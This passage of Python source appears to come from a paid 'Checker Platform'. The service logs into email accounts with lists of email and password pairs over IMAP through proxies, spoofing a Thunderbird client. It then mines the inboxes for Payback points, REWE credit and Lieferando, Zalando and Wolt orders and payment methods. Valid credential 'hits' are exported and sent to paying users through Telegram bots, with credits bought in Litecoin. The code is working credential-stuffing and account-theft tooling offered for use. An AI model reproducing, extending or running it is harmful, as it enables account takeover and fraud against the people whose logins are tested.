        except Exception: pass
    return out

def set_shop_discounts(d):
    cleaned = {}
    for k, v in (d or {}).items():
        try:
            pct = max(0.0, min(100.0, float(v)))
            if pct > 0: cleaned[str(k)] = pct
        except Exception: pass
    set_setting("shop_discounts", json.dumps(cleaned))

def calc_discounted_eur(pkg_id, base_eur):
    d = get_shop_discounts()
    pct = d.get(pkg_id, 0)
    if pct <= 0: return float(base_eur), 0.0
    final = round(float(base_eur) * (1 - pct / 100.0), 2)
    if final < 0.01: final = 0.01
    return final, pct

def platform_stats():
    with db() as c:
        online_cutoff = (datetime.utcnow() - timedelta(seconds=ONLINE_WINDOW_SEC)).isoformat()
        today_cutoff = (datetime.utcnow() - timedelta(days=1)).isoformat()
        return {
            "users": c.execute("SELECT COUNT(*) c FROM users").fetchone()["c"],
            "users_online": c.execute("SELECT COUNT(DISTINCT user_id) c FROM sessions_track WHERE last_ping>=?", (online_cutoff,)).fetchone()["c"],
            "jobs": c.execute("SELECT COUNT(*) c FROM jobs").fetchone()["c"],
            "jobs_done": c.execute("SELECT COUNT(*) c FROM jobs WHERE status='done'").fetchone()["c"],
            "jobs_running": c.execute("SELECT COUNT(*) c FROM jobs WHERE status='running'").fetchone()["c"],
            "hits": c.execute("SELECT COUNT(*) c FROM hits").fetchone()["c"],
            "total_balance": round(float(c.execute("SELECT COALESCE(SUM(balance),0) s FROM users").fetchone()["s"]), 2),
            "hits_today": c.execute("SELECT COUNT(*) c FROM hits WHERE created_at>=?", (today_cutoff,)).fetchone()["c"],
            "shop_pending": c.execute("SELECT COUNT(*) c FROM shop_orders WHERE status='pending'").fetchone()["c"],
            "shop_paid": c.execute("SELECT COUNT(*) c FROM shop_orders WHERE status='paid'").fetchone()["c"],
        }

def log_activity(user_id, tg_id, kind, detail="", ip=None, ua=None):
    try:
        with db() as c:
            c.execute("INSERT INTO activity_log(user_id,tg_id,kind,detail,ip,ua,created_at) VALUES(?,?,?,?,?,?,?)",
                      (user_id, tg_id, kind, detail, ip or "", (ua or "")[:250], datetime.utcnow().isoformat()))
    except Exception: pass

def get_activity(limit=100):
    with db() as c:
        return [dict(r) for r in c.execute("SELECT * FROM activity_log ORDER BY id DESC LIMIT ?", (limit,)).fetchall()]

def touch_session(sid, user_id, tg_id, ip, ua):
    now = datetime.utcnow().isoformat()
    with db() as c:
        r = c.execute("SELECT id FROM sessions_track WHERE sid=?", (sid,)).fetchone()
        if r:
            c.execute("UPDATE sessions_track SET last_ping=?, ip=?, ua=? WHERE sid=?", (now, ip or "", (ua or "")[:250], sid))
        else:
            c.execute("INSERT INTO sessions_track(user_id,tg_id,sid,ip,ua,last_ping,created_at) VALUES(?,?,?,?,?,?,?)",
                      (user_id, tg_id, sid, ip or "", (ua or "")[:250], now, now))

def cleanup_old_sessions(max_age_days=30):
    try:
        cutoff = (datetime.utcnow() - timedelta(days=max_age_days)).isoformat()
        with db() as c:
            c.execute("DELETE FROM sessions_track WHERE last_ping < ?", (cutoff,))
    except Exception: pass

def get_online_users():
    cutoff = (datetime.utcnow() - timedelta(seconds=ONLINE_WINDOW_SEC)).isoformat()
    with db() as c:
        rows = c.execute("""
            SELECT s.sid, s.tg_id, s.ip, s.ua, s.last_ping, s.created_at,
                   u.id AS user_id, u.username, u.display_name, u.role, u.banned,
                   u.total_hits, u.balance,
                   (SELECT COUNT(*) FROM hits h WHERE h.user_id=u.id) AS hits_count,
                   (SELECT COUNT(*) FROM jobs j WHERE j.user_id=u.id AND j.status='running') AS running_jobs
            FROM sessions_track s LEFT JOIN users u ON u.id = s.user_id
            WHERE s.last_ping >= ? ORDER BY s.last_ping DESC
        """, (cutoff,)).fetchall()
        return [dict(r) for r in rows]

def get_known_users_overview(limit=200):
    cutoff = (datetime.utcnow() - timedelta(seconds=ONLINE_WINDOW_SEC)).isoformat()
    with db() as c:
        rows = c.execute("""
            SELECT u.id, u.tg_id, u.username, u.display_name, u.role, u.banned,
                   u.balance, u.total_checks, u.total_hits, u.created_at, u.last_seen,
                   (SELECT COUNT(*) FROM hits h WHERE h.user_id=u.id) AS hits_count,
                   (SELECT COUNT(*) FROM jobs j WHERE j.user_id=u.id) AS jobs_count,
                   (SELECT MAX(last_ping) FROM sessions_track s WHERE s.user_id=u.id) AS last_online,
                   CASE WHEN EXISTS (SELECT 1 FROM sessions_track s2 WHERE s2.user_id=u.id AND s2.last_ping>=?)
                        THEN 1 ELSE 0 END AS is_online
            FROM users u ORDER BY is_online DESC, u.last_seen DESC LIMIT ?
        """, (cutoff, limit)).fetchall()
        return [dict(r) for r in rows]

def user_bot_token(user):
    if not user: return ""
    return (user.get("bot_token") or "").strip()

def tg_api_for(token):
    token = (token or "").strip()
    if not token: return None
    return "https://api.telegram.org/bot" + token

def tg_send_message(token, chat_id, text, parse_mode="HTML"):
    api = tg_api_for(token)
    if not api: return {"ok": False, "description": "Kein Bot-Token gesetzt"}
    try:
        data = json.dumps({"chat_id": chat_id, "text": text, "parse_mode": parse_mode,
                           "disable_web_page_preview": True}).encode("utf-8")
        req = urllib.request.Request(api + "/sendMessage", data=data, headers={"Content-Type": "application/json"})
        with urllib.request.urlopen(req, timeout=15) as r:
            return json.loads(r.read().decode()) if r.status == 200 else {"ok": False}
    except Exception as e:
        return {"ok": False, "description": str(e)}

def tg_send_document(token, chat_id, filename, content_bytes, caption=""):
    api = tg_api_for(token)
    if not api: return {"ok": False, "description": "Kein Bot-Token gesetzt"}
    try:
        boundary = "----WormShadow" + secrets.token_hex(8)
        parts = []
        parts.append(("--" + boundary + "\r\n").encode())
        parts.append(('Content-Disposition: form-data; name="chat_id"\r\n\r\n').encode())
        parts.append((str(chat_id) + "\r\n").encode())
        if caption:
            parts.append(("--" + boundary + "\r\n").encode())
            parts.append(('Content-Disposition: form-data; name="caption"\r\n\r\n').encode())
            parts.append((caption[:1000] + "\r\n").encode())
        parts.append(("--" + boundary + "\r\n").encode())
        parts.append(('Content-Disposition: form-data; name="document"; filename="%s"\r\n' % filename).encode())
        parts.append(b"Content-Type: text/plain\r\n\r\n")
        parts.append(content_bytes)
        parts.append(b"\r\n")
        parts.append(("--" + boundary + "--\r\n").encode())
        body = b"".join(parts)
        req = urllib.request.Request(api + "/sendDocument", data=body,
            headers={"Content-Type": "multipart/form-data; boundary=" + boundary})
        with urllib.request.urlopen(req, timeout=30) as r:
            return json.loads(r.read().decode()) if r.status == 200 else {"ok": False}
    except Exception as e:
        return {"ok": False, "description": str(e)}

def tg_get_me(token):
    api = tg_api_for(token)
    if not api: return None
    try:
        with urllib.request.urlopen(api + "/getMe", timeout=10) as r:
            return json.loads(r.read().decode())
    except Exception as e:
        return {"ok": False, "description": str(e)}

_ACTIVE_BOT_WORKERS = set()
BOT_POLL_LOCK = threading.Lock()

def bot_handle_command(token, chat_id, user, text):
    text = (text or "").strip()
    if not text.startswith("/"): return None
    cmd = text.split()[0].lower().split("@")[0]
    if cmd == "/start":
        name = user.get("display_name") or user.get("username") or "User"
        return (f"👋 <b>Willkommen, {name}!</b>\n\nTG-ID: <code>{user['tg_id']}</code>\n"
                f"Credits: <b>{int(user.get('balance') or 0):,}</b>\n\n"
                f"/balance /jobs /hits /sub /buy /help")
    if cmd == "/help":
        return "<b>Befehle:</b>\n/balance /jobs /hits /sub /renew /buy /web"
    if cmd == "/balance":
        return f"💰 <b>Guthaben:</b> {int(float(user.get('balance') or 0)):,} Credits"
    if cmd == "/jobs":
        jobs = get_user_jobs(user["id"], 5)
        if not jobs: return "📭 Keine Jobs"
        return "\n".join(["📋 <b>Letzte Jobs:</b>"] + [f"#{j['id']} · {j['mode']} · {j['status']} · {j['hits']} hits" for j in jobs])
    if cmd == "/hits":
        hits = get_user_hits(user["id"], 10)
        if not hits: return "📭 Keine Hits"
        return "\n".join(["🎯 <b>Letzte Hits:</b>"] + [f"<code>{h['email']}</code> · {h['mode']}" for h in hits[:10]])
    if cmd == "/sub":
        sub = get_user_subscription(user["id"])
        if not sub: return "📭 Kein Abo."
        return f"📦 Abo #{sub['id']} · {sub['plan_id']} · {sub['status']}"
    if cmd == "/buy": return "🛒 Dashboard → Shop"
    if cmd == "/web": return "🌐 Öffne das Dashboard."
    return None

def bot_polling_worker(token):
    api = tg_api_for(token)
    if not api: return
    offset = None
    while True:
        try:
            url = api + "/getUpdates?timeout=25"
            if offset: url += f"&offset={offset}"
            with urllib.request.urlopen(url, timeout=30) as r:
                data = json.loads(r.read().decode())
            if not data.get("ok"):
                time.sleep(5); continue
            for upd in data.get("result", []):
                offset = upd["update_id"] + 1
                msg = upd.get("message") or upd.get("edited_message")
                if not msg: continue
                chat = msg.get("chat") or {}
                chat_id = chat.get("id")
                text = msg.get("text") or ""
                if not chat_id or not text: continue
                u = get_user_by_tg(chat_id) or get_or_create_user(chat_id, chat.get("username"),
                    (chat.get("first_name") or "") + " " + (chat.get("last_name") or ""))
                if not u: continue
                reply = bot_handle_command(token, chat_id, u, text)
                if reply: tg_send_message(token, chat_id, reply)
        except urllib.error.HTTPError as e:
            time.sleep(15 if e.code == 409 else 8)
        except Exception:
            time.sleep(8)

def start_bot_worker_for(token):
    with BOT_POLL_LOCK:
        if token in _ACTIVE_BOT_WORKERS: return
        _ACTIVE_BOT_WORKERS.add(token)
    t = threading.Thread(target=bot_polling_worker_v4, args=(token,), daemon=True)
    t.start()

def scan_and_start_all_bot_workers():
    try:
        with db() as c:
            rows = c.execute("SELECT DISTINCT bot_token FROM users WHERE bot_token != ''").fetchall()
            tokens = [r["bot_token"] for r in rows if r["bot_token"]]
        login_tok = get_login_bot_token()
        if login_tok and login_tok not in tokens: tokens.append(login_tok)
        for tok in tokens: start_bot_worker_for(tok)
    except Exception: pass

def bot_scanner_worker():
    while True:
        time.sleep(300)
        try: scan_and_start_all_bot_workers()
        except Exception: pass

def start_bot_workers():
    scan_and_start_all_bot_workers()
    threading.Thread(target=bot_scanner_worker, daemon=True).start()

def reset_bot_webhook(token):
    api = tg_api_for(token)
    if not api: return False
    try:
        with urllib.request.urlopen(api + "/deleteWebhook?drop_pending_updates=true", timeout=8) as r:
            return json.loads(r.read().decode()).get("ok", False)
    except Exception: return False

def generate_login_code():
    return "".join(str(random.randint(0, 9)) for _ in range(LOGIN_CODE_LEN))

def get_login_bot_token():
    return (get_setting("login_bot_token", LOGIN_BOT_TOKEN_DEFAULT) or "").strip() or LOGIN_BOT_TOKEN_DEFAULT

def get_login_bot_username():
    u = (get_setting("login_bot_username", "") or "").strip()
    if u: return u.lstrip("@")
    tok = get_login_bot_token()
    if tok:
        try:
            info = tg_get_me(tok)
            if info and info.get("ok"):
                return (info.get("result") or {}).get("username") or LOGIN_BOT_USERNAME_DEFAULT
        except Exception: pass
    return LOGIN_BOT_USERNAME_DEFAULT

def create_login_code(tg_id):
    now = datetime.utcnow()
    with db() as c:
        r = c.execute("SELECT created_at FROM login_codes WHERE tg_id=? ORDER BY id DESC LIMIT 1", (tg_id,)).fetchone()
    if r:
        try:
            last = datetime.fromisoformat(r["created_at"])
            if (now - last).total_seconds() < LOGIN_CODE_COOLDOWN_SEC:
                return False, f"Bitte warte {int(LOGIN_CODE_COOLDOWN_SEC - (now - last).total_seconds())}s"
        except Exception: pass
    code = generate_login_code()
    exp = (now + timedelta(seconds=LOGIN_CODE_TTL_SEC)).isoformat()
    with db() as c:
        c.execute("INSERT INTO login_codes(tg_id, code, created_at, expires_at, used) VALUES(?,?,?,?,0)",
                  (tg_id, code, now.isoformat(), exp))
    return True, code

def verify_login_code(tg_id, code):
    code = (code or "").strip()
    if not code or len(code) != LOGIN_CODE_LEN: return False, "Code muss 6 Ziffern sein"
    now = datetime.utcnow()
    with db() as c:
        r = c.execute("SELECT * FROM login_codes WHERE tg_id=? AND used=0 ORDER BY id DESC LIMIT 1", (tg_id,)).fetchone()
        if not r: return False, "Kein aktiver Code."
        row = dict(r)
        try: exp = datetime.fromisoformat(row["expires_at"])
        except Exception: return False, "Code ungültig"
        if now > exp: return False, "Code abgelaufen."
        if not secrets.compare_digest(str(row["code"]), code): return False, "Code falsch"
        c.execute("UPDATE login_codes SET used=1 WHERE id=?", (row["id"],))
        return True, "OK"

def send_login_code(tg_id, code):
    tok = get_login_bot_token()
    if not tok: return False, "Kein Login-Bot."
    u = get_user_by_tg(tg_id)
    name = (u.get("display_name") or u.get("username") or f"TG {u['tg_id']}") if u else "User"
    txt = (f"🔐 <b>Checker Platform Login</b>\n\nHallo <b>{name}</b>,\n\n"
           f"Dein Code: <code>{code}</code>\n\nGültig für 5 Minuten.")
    r = tg_send_message(tok, tg_id, txt)
    if r and r.get("ok"): return True, "Code gesendet"
    return False, (r or {}).get("description", "Telegram-Fehler")

# ===================== HITS EXPORT =====================
def format_hits_text(mode, hits):
    lines = []
    lines.append("=" * 60)
    lines.append("CHECKER PLATFORM — HITS EXPORT")
    lines.append("Mode: " + str(mode).upper())
    lines.append("Generated: " + datetime.utcnow().strftime("%Y-%m-%d %H:%M:%S UTC"))
    lines.append("Total: " + str(len(hits)))
    lines.append("=" * 60)
    lines.append("")
    for i, h in enumerate(hits, 1):
        extra = h.get("extra") or {}
        alive = h.get("alive", -1)
        alive_tag = "" if alive == -1 else (" [ALIVE]" if alive else " [DEAD]")
        lines.append("#%d | %s%s" % (i, h["email"], alive_tag))
        lines.append("    pass: %s" % h["password"])
        if mode == MODE_PAYBACK:
            lines.append("    points: %s" % extra.get("points", 0))
            lines.append("    name: %s" % extra.get("name", "?"))
        elif mode == MODE_REWE:
            lines.append("    balance: %s EUR" % extra.get("amount", 0))
        else:
            for k, v in extra.items():
                if k.startswith("_"): continue
                lines.append("    %s: %s" % (k, v))
        if h.get("has_2fa"): lines.append("    2FA: YES")
        lines.append("")
    return "\n".join(lines)

def send_hits_to_telegram(job_id, user=None):
    j = get_job(job_id)
    if not j: return False, "Job nicht gefunden"
    if not user:
        with db() as c:
            r = c.execute("SELECT * FROM users WHERE id=?", (j["user_id"],)).fetchone()
            user = dict(r) if r else None
    if not user: return False, "User nicht gefunden"
    token = user_bot_token(user)
    if not token: return False, "Kein eigener Bot-Token"
    hits = get_job_hits(job_id)
    if not hits: return False, "Keine Hits in diesem Job"
    content = format_hits_text(j["mode"], hits).encode("utf-8")
    fname = "hits_job%d_%s_%s.txt" % (job_id, j["mode"], datetime.utcnow().strftime("%Y%m%d_%H%M%S"))
    caption = "📦 Job #%d · %s\n✅ %d hits" % (job_id, j["mode"], len(hits))
    r = tg_send_document(token, user["tg_id"], fname, content, caption)
    if r and r.get("ok"): return True, "Gesendet an Telegram"
    return False, (r or {}).get("description", "Telegram-Fehler")

# ===================== LTC RATE =====================
def fetch_ltc_eur_rate():
    try:
        with urllib.request.urlopen("https://api.coingecko.com/api/v3/simple/price?ids=litecoin&vs_currencies=eur", timeout=8) as r:
            data = json.loads(r.read().decode())
        rate = float(data["litecoin"]["eur"])
        if rate > 0:
            LTC_RATE_LIVE.update({"value": rate, "ts": time.time(), "source": "coingecko", "connected": True})
            return rate
    except Exception: pass
    return LTC_RATE_LIVE["value"]

def get_ltc_eur_rate():
    return LTC_RATE_LIVE["value"]

def ltc_rate_worker():
    fetch_ltc_eur_rate()
    while True:
        time.sleep(LTC_RATE_REFRESH_SEC)
        try: fetch_ltc_eur_rate()
        except Exception: pass

def start_ltc_rate_worker():
    threading.Thread(target=ltc_rate_worker, daemon=True).start()

def eur_to_ltc(eur):
    try:
        rate = get_ltc_eur_rate() or LTC_EUR_RATE
        return round(eur / rate, 8)
    except Exception: return 0.0

# ===================== IMAP HELPERS =====================
def get_imap_server(e):
    try: d = e.split("@", 1)[1].lower()
    except Exception: return None
    return FIXED_SERVERS.get(d, "imap." + d)

def decode_str(s):
    try:
        parts = decode_header(s or "")
        out = ""
        for p, enc in parts:
            out += p.decode(enc or "utf-8", errors="ignore") if isinstance(p, bytes) else p
        return out
    except Exception: return str(s or "")

def get_sender_and_name(msg):
    raw = msg.get("From", "") or ""
    try: raw = decode_str(raw)
    except Exception: pass
    name, addr = parseaddr(raw)
    return (addr or "").strip().lower(), (name or "").strip().strip('"')

def get_body_and_pdfs(msg):
    text, pdfs = "", []
    try:
        if msg.is_multipart():
            for part in msg.walk():
                ct = part.get_content_type()
                fn = part.get_filename()
                if ct in ("text/plain", "text/html"):
                    try: text += part.get_payload(decode=True).decode("utf-8", errors="ignore") + "\n"
                    except Exception: pass
                elif fn and fn.lower().endswith(".pdf"):
                    try: pdfs.append(part.get_payload(decode=True))
                    except Exception: pass
        else:
            try: text = msg.get_payload(decode=True).decode("utf-8", errors="ignore")
            except Exception: pass
    except Exception: pass
    return text, pdfs

def detect_2fa(imap):
    try:
        typ, data = imap.capability()
        caps = " ".join(x.decode(errors="ignore") if isinstance(x, bytes) else str(x) for x in (data or [])).lower()
        return "auth=xoauth2" in caps or "auth=oauthbearer" in caps
    except Exception: return False

_2FA_SUBJECT_PATTERNS = [
    r"2[\-\s]?faktor", r"zwei[\-\s]?faktor", r"two[\-\s]?factor",
    r"bestätigungscode", r"verification code", r"sicherheitscode",
    r"security code", r"einmalcode", r"einmal[\-\s]?passwort",
    r"one[\-\s]?time", r"authentifizierung", r"authentication",
    r"verify your", r"anmeldecode", r"login.?code",
]

def detect_2fa_from_mail(msg):
    try:
        subject = decode_str(msg.get("Subject", "")) or ""
        body, _ = get_body_and_pdfs(msg)
        text = (subject + " " + (body or "")).lower()
        for p in _2FA_SUBJECT_PATTERNS:
            if re.search(p, text, re.I): return True
    except Exception: pass
    return False

def imap_send_id(imap, name="Thunderbird", version="115.0", vendor="Mozilla"):
    try:
        args = [("name", name), ("version", version), ("vendor", vendor), ("support-email", "support@mozilla.org")]
        payload = '("' + '" "'.join(f'{k} {v}' for k, v in args) + '")'
        typ, _ = imap._simple_command("ID", payload)
        try: imap._untagged_response(typ, None, "ID")
        except Exception: pass
        return typ == "OK"
    except Exception: return False

def mail_alive_check(server, email_addr, password, timeout=10):
    try:
        imap = imaplib.IMAP4_SSL(server, timeout=timeout)
        try:
            imap.login(email_addr, password)
            try: imap.select("INBOX", readonly=True)
            except Exception: pass
            try: imap.logout()
            except Exception: pass
            return True
        except imaplib.IMAP4.error:
            try: imap.logout()
            except Exception: pass
            return False
        except Exception: return None
    except Exception: return None

def async_mail_alive_check(hit_id, email_addr, password):
    def _run():
        server = get_imap_server(email_addr)
        if not server: return
        alive = mail_alive_check(server, email_addr, password)
        if alive is None: return
        try:
            with db() as c: c.execute("UPDATE hits SET alive=? WHERE id=?", (1 if alive else 0, hit_id))
        except Exception: pass
    threading.Thread(target=_run, daemon=True).start()

def try_login(imap, e, p):
    for u in (e, e.split("@")[0]):
        try: imap.login(u, p); return True
        except Exception: continue
    return False

def search_uids(imap, variants):
    found = set()
    for v in variants:
        try:
            r, d = imap.uid("search", None, v)
            if r == "OK" and d and d[0]: found.update(d[0].split())
        except Exception: pass
    return list(found)

def sorted_uids(uids):
    try: return sorted(uids, key=lambda x: int(x), reverse=True)
    except Exception: return list(reversed(uids))

def gmail_search(imap, query):
    try:
        typ, data = imap.uid("search", None, "X-GM-RAW", f'"{query}"')
        if typ == "OK" and data and data[0]: return data[0].split()
    except Exception: pass
    return []

def is_gmail(email_addr):
    return "@gmail.com" in email_addr.lower() or "@googlemail.com" in email_addr.lower()

def _open_http_ssl(server, proxy, timeout=20):
    import ssl as _ssl, socket as _socket, base64
    host = proxy["host"]; port = int(proxy["port"])
    user = proxy.get("user") or ""; pw = proxy.get("pass") or ""
    raw = _socket.create_connection((host, port), timeout=timeout); raw.settimeout(timeout)
    auth = ""
    if user:
        token = base64.b64encode(f"{user}:{pw}".encode()).decode()
        auth = f"Proxy-Authorization: Basic {token}\r\n"
    raw.sendall(f"CONNECT {server}:993 HTTP/1.1\r\nHost: {server}:993\r\n{auth}\r\n".encode())
    resp = raw.recv(4096)
    if b"200" not in resp.split(b"\r\n", 1)[0]:
        raw.close(); raise RuntimeError(f"HTTP proxy CONNECT failed")
    ctx = _ssl.create_default_context()
    ssl_sock = ctx.wrap_socket(raw, server_hostname=server)
    imap = imaplib.IMAP4_SSL(server, timeout=timeout)
    imap.sock = ssl_sock; imap.file = ssl_sock.makefile("rb")
    return imap

def open_imap_with_proxy(server, proxy, timeout=20):
    if not proxy: return imaplib.IMAP4_SSL(server, timeout=timeout)
    ptype = (proxy.get("type") or "socks5").lower()
    if ptype == "http": return _open_http_ssl(server, proxy, timeout)
    try:
        import socks
        sock = socks.socksocket()
        sock.set_proxy(socks.SOCKS5, proxy["host"], int(proxy["port"]),
                       username=proxy.get("user") or None, password=proxy.get("pass") or None)
        sock.settimeout(timeout); sock.connect((server, 993))
        ssl_sock = __import__("ssl").wrap_socket(sock, server_hostname=server)
        imap = imaplib.IMAP4_SSL(server, timeout=timeout)
        imap.sock = ssl_sock; imap.file = ssl_sock.makefile("rb")
        return imap
    except ImportError: raise
    except Exception: raise

# ===================== CHECKERS =====================
def find_points(text):
    if not text: return None
    t = re.sub(r"<[^>]+>", " ", text.replace("\u00a0", " "))
    t = re.sub(r"\s+", " ", t)
    for p in [r"Punktestand[:\s]([0-9]{1,3}(?:[.,][0-9]{3})*|[0-9]+)",
              r"([0-9]{1,3}(?:[.,][0-9]{3})*|[0-9]+) Punkte"]:
        for m in re.finditer(p, t, re.I):
            try:
                v = int(m.group(1).replace(".", "").replace(",", ""))
                if v > 0: return v
            except ValueError: pass
    return None

def find_points_pdf(data):
    if not PDF_OK: return None
    try:
        r = PdfReader(io.BytesIO(data))
        return find_points("".join((p.extract_text() or "") + "\n" for p in r.pages[:5]))
    except Exception: return None

def check_payback(imap, e, p, has_2fa, stop_cb):
    st, _ = imap.select("inbox")
    if st != "OK": return None, "SELECT_FAIL"
    uids = sorted_uids(search_uids(imap, ['(FROM "payback.de")', '(FROM "payback")', '(SUBJECT "Punktestand")']))
    latest, name, found = None, "", False
    for uid in uids:
        if stop_cb(): break
        try:
            typ, md = imap.uid("fetch", uid, "(RFC822)")
            if typ != "OK" or not md or not isinstance(md[0], tuple): continue
            msg = email.message_from_bytes(md[0][1])
            sender, display = get_sender_and_name(msg)
            if "payback.de" not in sender: continue
            found = True
            if not name and display: name = display
            subj = decode_str(msg.get("Subject", ""))
            body, pdfs = get_body_and_pdfs(msg)
            pts = find_points(subj + " " + body)
            if pts is None:
                for pdf in pdfs:
                    pts = find_points_pdf(pdf)
                    if pts: break
            if pts and pts > 0: latest = pts; break
        except Exception: continue
    if not found: return None, "NO_TARGET"
    if latest is None: return None, "NO_VALUE"
    return {"email": e, "password": p, "points": latest, "name": name or "?", "has_2fa": has_2fa}, None

LIEFERANDO_DOMAINS = ("lieferando.de", "lieferando.at", "lieferando.com", "lieferando.fr")
PAYMENT_PATTERNS = [
    (r"\bpaypal\b", "PayPal"), (r"\bkreditkarte\b", "Kreditkarte"), (r"\bvisa\b", "Visa"),
    (r"\bmastercard\b", "Mastercard"), (r"\blastschrift\b", "Lastschrift"), (r"\bsepa\b", "SEPA"),
    (r"\bbar(?:zahlung)?\b", "Bar"), (r"\bklarna\b", "Klarna"), (r"\brechnung\b", "Rechnung"),
]

def find_payment_methods_all(text):
    if not text: return ["keine Angabe"]
    t = re.sub(r"<[^>]+>", " ", text)
    found = []
    for p, label in PAYMENT_PATTERNS:
        if re.search(p, t, re.I) and label not in found: found.append(label)
    return found or ["keine Angabe"]

def is_lieferando_order(subject, sender):
    if not any(d in sender for d in LIEFERANDO_DOMAINS): return False
    return any(k in (subject or "").lower() for k in ["bestell", "order", "lieferung", "bestellbest"])

def check_lieferando(imap, e, p, has_2fa, stop_cb):
    st, _ = imap.select("inbox")
    if st != "OK": return None, "SELECT_FAIL"
    uids = sorted_uids(search_uids(imap, ['(FROM "lieferando.de")', '(FROM "lieferando")', '(SUBJECT "Bestellung")']))
    orders, pays, found = 0, set(), False
    for uid in uids:
        if stop_cb(): break
        try:
            typ, md = imap.uid("fetch", uid, "(RFC822)")
            if typ != "OK" or not md or not isinstance(md[0], tuple): continue
            msg = email.message_from_bytes(md[0][1])
            sender, _ = get_sender_and_name(msg)
            subj = decode_str(msg.get("Subject", ""))
            if not is_lieferando_order(subj, sender): continue
            found = True; orders += 1
            body, pdfs = get_body_and_pdfs(msg)
            full = subj + " " + body
            for pdf in pdfs:
                if PDF_OK:
                    try:
                        r = PdfReader(io.BytesIO(pdf))
                        for pg in r.pages[:3]: full += " " + (pg.extract_text() or "")
                    except Exception: pass
            for pl in find_payment_methods_all(full):
                if pl != "keine Angabe": pays.add(pl)
        except Exception: continue
    if not found or orders == 0: return None, "NO_TARGET"
    return {"email": e, "password": p, "has_2fa": has_2fa, "orders_count": orders,
            "payments": sorted(pays) if pays else ["keine Angabe"]}, None

def find_amount(text):
    if not text: return None
    t = text.replace("&nbsp;", " ").replace("&euro;", "EUR").replace("\u00a0", " ")
    t = re.sub(r"<[^>]+>", " ", t); t = re.sub(r"\s+", " ", t)
    for p in [r"Bonus[\s\-]?Guthaben[:\s]*(?:EUR)?\s*([0-9]{1,6}[.,][0-9]{2})",
              r"Guthaben[:\s]+(?:EUR)?\s*([0-9]{1,6}[.,][0-9]{2})",
              r"([0-9]{1,3}[.,][0-9]{2})\s*EUR"]:
        m = re.search(p, t, re.I)
        if m:
            try:
                v = float(m.group(1).replace(",", "."))
                if v > 0: return v
            except ValueError: pass
    return None

def find_amount_pdf(data):
    if not PDF_OK: return None
    try:
        r = PdfReader(io.BytesIO(data))
        return find_amount("".join((p.extract_text() or "") + "\n" for p in r.pages[:5]))
    except Exception: return None

def check_rewe(imap, e, p, has_2fa, stop_cb):
    st, _ = imap.select("inbox")
    if st != "OK": return None, "SELECT_FAIL"
    uids = sorted_uids(search_uids(imap, ['(FROM "ebon@mailing.rewe.de")', '(FROM "mailing.rewe.de")', '(FROM "rewe.de")']))
    latest, found = None, False
    for uid in uids:
        if stop_cb(): break
        try:
            typ, md = imap.uid("fetch", uid, "(RFC822)")
            if typ != "OK" or not md or not isinstance(md[0], tuple): continue
            msg = email.message_from_bytes(md[0][1])
            sender, _ = get_sender_and_name(msg)
            if sender != REWE_TARGET: continue
            found = True
            subj = decode_str(msg.get("Subject", ""))
            body, pdfs = get_body_and_pdfs(msg)
            amt = find_amount(subj + " " + body)
            if amt is None:
                for pdf in pdfs:
                    amt = find_amount_pdf(pdf)
                    if amt: break
            if amt and amt > 0: latest = amt; break
        except Exception: continue
    if not found: return None, "NO_TARGET"
    if latest is None: return None, "NO_VALUE"
    return {"email": e, "password": p, "amount": latest, "has_2fa": has_2fa}, None

def is_zalando_order(subject, sender):
    if ZALANDO_TARGET not in sender and "zalando.de" not in sender: return False
    s = (subject or "").lower()
    return any(k in s for k in ["bestell", "order", "versand", "versendet", "rechnung", "lieferung"])

def check_zalando(imap, e, p, has_2fa, stop_cb):
    st, _ = imap.select("inbox")
    if st != "OK": return None, "SELECT_FAIL"
    if is_gmail(e): uids = sorted_uids(gmail_search(imap, "from:zalando.de"))
    else: uids = sorted_uids(search_uids(imap, ['(FROM "noreply@zalando.de")', '(FROM "zalando.de")', '(SUBJECT "Bestellung")']))
    orders, found, latest_subj = 0, False, ""
    for uid in uids:
        if stop_cb(): break
        try:
            typ, md = imap.uid("fetch", uid, "(RFC822)")
            if typ != "OK" or not md or not isinstance(md[0], tuple): continue
            msg = email.message_from_bytes(md[0][1])
            sender, _ = get_sender_and_name(msg)
            subj = decode_str(msg.get("Subject", ""))
            if not is_zalando_order(subj, sender): continue
            found = True; orders += 1
            if not latest_subj: latest_subj = subj[:80]
        except Exception: continue
    if not found or orders == 0: return None, "NO_TARGET"
    return {"email": e, "password": p, "has_2fa": has_2fa, "orders_count": orders, "latest_subject": latest_subj}, None

def is_zalando_lounge_order(subject, sender):
    s_sender = (sender or "").lower()
    if not any(d in s_sender for d in ZALANDO_LOUNGE_TARGETS): return False
    s = (subject or "").lower()
    return any(k in s for k in ["bestell", "order", "versand", "rechnung", "lieferung", "auftrag", "willkommen"])

def check_zalando_lounge(imap, e, p, has_2fa, stop_cb):
    st, _ = imap.select("inbox")
    if st != "OK": return None, "SELECT_FAIL"
    if is_gmail(e): uids = sorted_uids(gmail_search(imap, "from:zalando-lounge.de OR from:lounge.zalando.de"))
    else: uids = sorted_uids(search_uids(imap, ['(FROM "noreply@zalando-lounge.de")', '(FROM "zalando-lounge.de")', '(FROM "lounge.zalando.de")']))
    orders, found, latest_subj, total_sum = 0, False, "", 0.0
    for uid in uids:
        if stop_cb(): break
        try:
            typ, md = imap.uid("fetch", uid, "(RFC822)")
            if typ != "OK" or not md or not isinstance(md[0], tuple): continue
            msg = email.message_from_bytes(md[0][1])
            sender, _ = get_sender_and_name(msg)
            subj = decode_str(msg.get("Subject", ""))
            if not is_zalando_lounge_order(subj, sender): continue
            found = True; orders += 1
            if not latest_subj: latest_subj = subj[:80]
            body, pdfs = get_body_and_pdfs(msg)
            full = subj + " " + body
            v = _find_amount_from_body(full)
            if v: total_sum += v
        except Exception: continue
    if not found or orders == 0: return None, "NO_TARGET"
    return {"email": e, "password": p, "has_2fa": has_2fa, "orders_count": orders,
            "total_eur": round(total_sum, 2), "latest_subject": latest_subj}, None

def is_wolt_order(subject, sender):
    if not any(d in sender for d in WOLT_TARGETS): return False
    s = (subject or "").lower()
    return any(k in s for k in ["bestell", "order", "lieferung", "delivery", "receipt", "beleg"])

def check_wolt(imap, e, p, has_2fa, stop_cb):
    st, _ = imap.select("inbox")
    if st != "OK": return None, "SELECT_FAIL"
    if is_gmail(e): uids = sorted_uids(gmail_search(imap, "from:wolt.com"))
    else: uids = sorted_uids(search_uids(imap, ['(FROM "noreply@wolt.com")', '(FROM "no-reply@wolt.com")', '(FROM "wolt.com")']))
    orders, pays, found = 0, set(), False
    for uid in uids:
        if stop_cb(): break
        try:
